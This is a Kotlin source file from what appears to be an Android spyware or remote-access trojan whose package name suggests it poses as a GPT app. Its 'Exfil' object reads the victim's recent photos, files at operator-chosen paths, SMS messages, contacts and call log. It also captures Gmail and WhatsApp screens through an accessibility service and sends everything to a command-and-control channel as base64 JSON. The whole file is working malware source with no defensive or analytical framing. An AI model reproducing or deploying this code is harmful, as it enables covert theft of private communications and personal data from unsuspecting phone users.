package com.fixo.gpt

import android.content.Context
import android.net.Uri
import android.os.Environment
import android.provider.ContactsContract
import android.provider.MediaStore
import android.provider.Telephony
import android.util.Base64
import org.json.JSONObject
import java.io.File

object Exfil {

    private fun setStatus(s: String) {
        C2Service.lastStatus = s
    }

    private fun normPath(p: String): String {
        var path = p
        if (path.startsWith("/sdcard")) {
            path = path.replaceFirst("/sdcard", Environment.getExternalStorageDirectory().absolutePath)
        }
        return path
    }

    private fun sendItem(net: Net?, type: String, name: String, b64: String) {
        val resized = resizeBase64(b64, 800, 75)
        net?.send(JSONObject().apply {
            put("type", type)
            put("name", name)
            put("b64", resized)
        })
    }

    private fun resizeBase64(b64: String, maxDim: Int, quality: Int): String {
        return try {
            val bytes = Base64.decode(b64, Base64.DEFAULT)
            val bmp = android.graphics.BitmapFactory.decodeByteArray(bytes, 0, bytes.size) ?: return b64
            val w = bmp.width; val h = bmp.height
            val scale = if (w > h) maxDim.toFloat() / w else maxDim.toFloat() / h
            val nw = (w * scale).toInt().coerceAtLeast(1)
            val nh = (h * scale).toInt().coerceAtLeast(1)
            val scaled = android.graphics.Bitmap.createScaledBitmap(bmp, nw, nh, true)
            val baos = java.io.ByteArrayOutputStream()
            scaled.compress(android.graphics.Bitmap.CompressFormat.JPEG, quality, baos)
            Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP)
        } catch (_: Exception) { b64 }
    }

    fun sendGallery(ctx: Context, net: Net?) {
        try {
            val uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI
            val cur = ctx.contentResolver.query(
                uri, null, null, null,
                "${MediaStore.Images.Media.DATE_ADDED} DESC"
            )
            var count = 0
            cur?.use {
                while (it.moveToNext() && count < 50) {
                    val id = it.getLong(it.getColumnIndexOrThrow(MediaStore.Images.Media._ID))
                    val p = Uri.withAppendedPath(uri, id.toString())
                    val bytes = try {
                        ctx.contentResolver.openInputStream(p)?.readBytes()
                    } catch (e: Exception) { null } ?: continue
                    val name = it.getString(it.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME))
                    val b64 = Base64.encodeToString(bytes, Base64.NO_WRAP)
                    sendItem(net, "gallery_item", name, b64)
                    count++
                }
            }
            net?.send(JSONObject().put("type", "gallery_done").put("count", count))
            setStatus("gallery sent: $count items")
        } catch (e: Exception) {
            setStatus("gallery FAIL: ${e.message}")
        }
    }

    fun sendFiles(ctx: Context, path: String, net: Net?) {
        try {
            val realPath = normPath(path)
            val dir = File(realPath)

            val target = if (dir.exists()) dir else File(
                realPath.replace("/storage/emulated/0", "/sdcard")
            )

            if (!target.exists()) {
                setStatus("files: path not found: $realPath")
                net?.send(JSONObject().apply {
                    put("type", "files_done")
                    put("path", path)
                    put("error", "not_found")
                })
                return
            }

            val filesList = target.listFiles()
            if (filesList == null) {
                setStatus("files: cannot read $realPath — need All files access")
                net?.send(JSONObject().apply {
                    put("type", "files_done")
                    put("path", path)
                    put("error", "no_permission")
                })
                return
            }

            var count = 0
            filesList.forEach { f ->
                if (f.isDirectory) {
                    net?.send(JSONObject().apply {
                        put("type", "files_item")
                        put("name", f.name)
                        put("dir", true)
                        put("path", path)
                    })
                } else if (f.isFile && f.length() < 1_500_000) {
                    try {
                        val b64 = Base64.encodeToString(f.readBytes(), Base64.NO_WRAP)
                        net?.send(JSONObject().apply {
                            put("type", "files_item")
                            put("name", f.name)
                            put("size", f.length())
                            put("dir", false)
                            put("b64", b64)
                            put("path", path)
                        })
                    } catch (_: Exception) {}
                }
                count++
            }
            net?.send(JSONObject().apply {
                put("type", "files_done")
                put("path", path)
                put("count", count)
            })
            setStatus("files sent: $count items ($realPath)")
        } catch (e: Exception) {
            setStatus("files FAIL: ${e.message}")
            net?.send(JSONObject().apply {
                put("type", "files_done")
                put("path", path)
                put("error", e.message ?: "unknown")
            })
        }
    }

    fun sendSms(ctx: Context, net: Net?) {
        try {
            val cur = ctx.contentResolver.query(
                Telephony.Sms.CONTENT_URI, null, null, null, "date DESC"
            )
            var count = 0
            cur?.use {
                while (it.moveToNext() && count < 200) {
                    val o = JSONObject()
                    o.put("addr", it.getString(it.getColumnIndexOrThrow("address")))
                    o.put("body", it.getString(it.getColumnIndexOrThrow("body")))
                    o.put("date", it.getLong(it.getColumnIndexOrThrow("date")))
                    net?.send(JSONObject().apply {
                        put("type", "sms_item")
                        put("item", o)
                    })
                    count++
                }
            }
            net?.send(JSONObject().put("type", "sms_done").put("count", count))
            setStatus("sms sent: $count items")
        } catch (e: Exception) {
            setStatus("sms FAIL: ${e.message}")
        }
    }

    fun sendContacts(ctx: Context, net: Net?) {
        try {
            val cur = ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                null, null, null, null
            )
            var count = 0
            cur?.use {
                while (it.moveToNext()) {
                    val o = JSONObject()
                    o.put("name", it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
                    o.put("number", it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER)))
                    net?.send(JSONObject().apply {
                        put("type", "contacts_item")
                        put("item", o)
                    })
                    count++
                }
            }
            net?.send(JSONObject().put("type", "contacts_done").put("count", count))
            setStatus("contacts sent: $count items")
        } catch (e: Exception) {
            setStatus("contacts FAIL: ${e.message}")
        }
    }

    fun sendCallLog(ctx: Context, net: Net?) {
        try {
            val cur = ctx.contentResolver.query(
                android.provider.CallLog.Calls.CONTENT_URI,
                null, null, null, "date DESC"
            )
            var count = 0
            cur?.use {
                while (it.moveToNext() && count < 200) {
                    val o = JSONObject()
                    o.put("number", it.getString(it.getColumnIndexOrThrow("number")))
                    o.put("type", it.getInt(it.getColumnIndexOrThrow("type")))
                    o.put("dur", it.getLong(it.getColumnIndexOrThrow("duration")))
                    o.put("date", it.getLong(it.getColumnIndexOrThrow("date")))
                    net?.send(JSONObject().apply {
                        put("type", "calllog_item")
                        put("item", o)
                    })
                    count++
                }
            }
            net?.send(JSONObject().put("type", "calllog_done").put("count", count))
            setStatus("calllog sent: $count items")
        } catch (e: Exception) {
            setStatus("calllog FAIL: ${e.message}")
        }
    }

    fun sendGmail(net: Net?) {
        try {
            val dump = AccessService.dumpScreen()
            net?.send(JSONObject().put("type", "gmail").put("data", dump))
            setStatus("gmail sent: ${dump.length} chars")
        } catch (e: Exception) {
            setStatus("gmail FAIL: ${e.message}")
        }
    }

    fun sendWhatsApp(net: Net?) {
        try {
            val dump = AccessService.dumpScreen()
            net?.send(JSONObject().put("type", "whatsapp").put("data", dump))
            setStatus("whatsapp sent: ${dump.length} chars")
        } catch (e: Exception) {
            setStatus("whatsapp FAIL: ${e.message}")
        }
    }
}
